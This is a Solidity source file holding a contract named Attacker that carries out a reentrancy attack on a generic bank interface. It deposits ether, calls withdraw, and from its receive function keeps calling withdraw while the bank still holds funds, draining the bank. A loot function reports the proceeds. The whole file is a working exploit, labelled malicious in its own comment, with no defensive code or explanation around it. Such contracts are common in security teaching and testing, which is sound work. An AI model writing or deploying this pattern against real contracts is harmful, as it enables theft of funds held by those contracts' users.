// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IBank {
    function deposit() external payable;
    function withdraw() external;
    function balanceOf(address) external view returns (uint256);
}

/// @title Attacker — a malicious contract that re-enters the bank on receive.
contract Attacker {
    IBank public bank;
    uint256 public deposited;

    constructor(address _bank) {
        bank = IBank(_bank);
    }

    function attack() external payable {
        deposited = msg.value;
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        // Re-enter while the bank still believes we have a balance.
        if (address(bank).balance >= deposited) {
            bank.withdraw();
        }
    }

    function loot() external view returns (uint256) {
        return address(this).balance;
    }
}
